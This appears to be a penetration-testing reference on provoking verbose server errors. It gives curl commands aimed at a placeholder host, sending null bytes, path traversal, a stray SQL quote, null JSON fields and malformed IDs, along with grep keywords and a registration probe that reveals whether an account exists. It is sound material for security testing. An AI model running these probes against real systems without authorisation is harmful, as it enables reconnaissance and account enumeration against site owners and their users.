# Error-Trigger Inputs

Input designed to break parsing/routing so the server answers with a verbose error. The finding is
the **content** of the error, never the fact that an error occurred.

## Path-level triggers

```
/nonexistent
/%00
/..
/error
/debug
```

```bash
for path in "/nonexistent" "/%00" "/.." "/error" "/debug"; do
  curl --max-time 30 --connect-timeout 10 -sk "https://target.com$path" \
    | grep -iE "stack|trace|exception|error|warning|debug|line [0-9]+" | head -5
done
```

## Parameter / body triggers

```bash
# Broken quoting in a query parameter -> SQL error, DB type, table names
curl --max-time 30 --connect-timeout 10 -sk "https://target.com/api/users?id='"

# Null where a string is expected -> deserialization / validation stack trace
curl --max-time 30 --connect-timeout 10 -sk -X POST "https://target.com/api/login" -d '{"username":null}'

# Null byte in a search term -> template / framework error
curl --max-time 30 --connect-timeout 10 -sk "https://target.com/search?q=%00"

# Structurally wrong body against a typed endpoint
curl --max-time 30 --connect-timeout 10 -sk -X POST -H "Content-Type: application/json" \
  -d '{"invalid":"data"}' "https://target.com/api/users"
```

## Identifier-format triggers

Send these as the path id — each breaks a different layer (type cast, range check, ORM lookup):

```
/users/invalid-id-format
/users/-1
/users/0
```

## What to read in the response

| Error type | What it leaks |
|---|---|
| Stack trace / traceback | Absolute file paths, line numbers, framework + version |
| SQL error | Table names, column names, DB engine and version |
| Deserialization error | Class names, serialization format, package structure |
| Template error | Template paths, template engine identity |

Grep keywords for automated triage:

```
stack trace|traceback|at com\.|at org\.|file "|line |exception|sql|query
```

## Account-existence messages

Distinct from stack traces — the flow itself is the oracle. Register or reset with a known-good
address and compare against an unknown one:

```bash
curl --max-time 30 --connect-timeout 10 -sk -X POST -H "Content-Type: application/json" \
  -d '{"email":"duplicate@test.com"}' "https://target.com/api/register"
```

Leaking response: `User with email duplicate@test.com already exists`.
Safe response: a generic `Registration failed`.
